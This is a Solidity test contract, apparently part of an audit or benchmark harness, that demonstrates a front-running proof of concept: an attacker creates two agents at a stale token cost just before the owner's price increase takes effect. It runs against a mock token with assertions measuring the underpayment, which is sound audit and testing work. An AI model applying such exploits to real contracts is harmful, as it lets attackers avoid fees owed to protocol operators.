// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9101_L11_r3 is ExhibitHarness {
    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        address attacker = address(0xBEEF);
        address feeWallet = blueprint.feeCollectionWalletAddress();

        _attacker(attacker);
        _victim(feeWallet);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        mockToken.mint(attacker, 2000e18);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        uint256 feeBefore = mockToken.balanceOf(feeWallet);

        vm.startPrank(attacker);
        bytes32 r1 = blueprint.createAgentWithToken(
            bytes32(uint256(1)), "proposal", address(0), "url", address(mockToken)
        );
        bytes32 r2 = blueprint.createAgentWithToken(
            bytes32(uint256(2)), "proposal", address(0), "url", address(mockToken)
        );
        vm.stopPrank();

        uint256 paid = mockToken.balanceOf(feeWallet) - feeBefore;
        assertEq(paid, 200e18, "attacker paid stale old cost");
        assertTrue(r1 != bytes32(0) && r2 != bytes32(0), "agents created at stale cost");

        // Owner's pending cost increase lands after the attacker's front-run batch.
        blueprint.setCreateAgentTokenCost(address(mockToken), 1000e18);
        assertEq(
            blueprint.paymentOpCostMp(address(mockToken), blueprint.CREATE_AGENT_OP()),
            1000e18,
            "new cost not set"
        );

        // Two agents should have cost 2000e18 at the new price, but attacker paid only 200e18.
        assertLt(paid, 2000e18, "attacker underpaid versus intended new cost");
    }
}
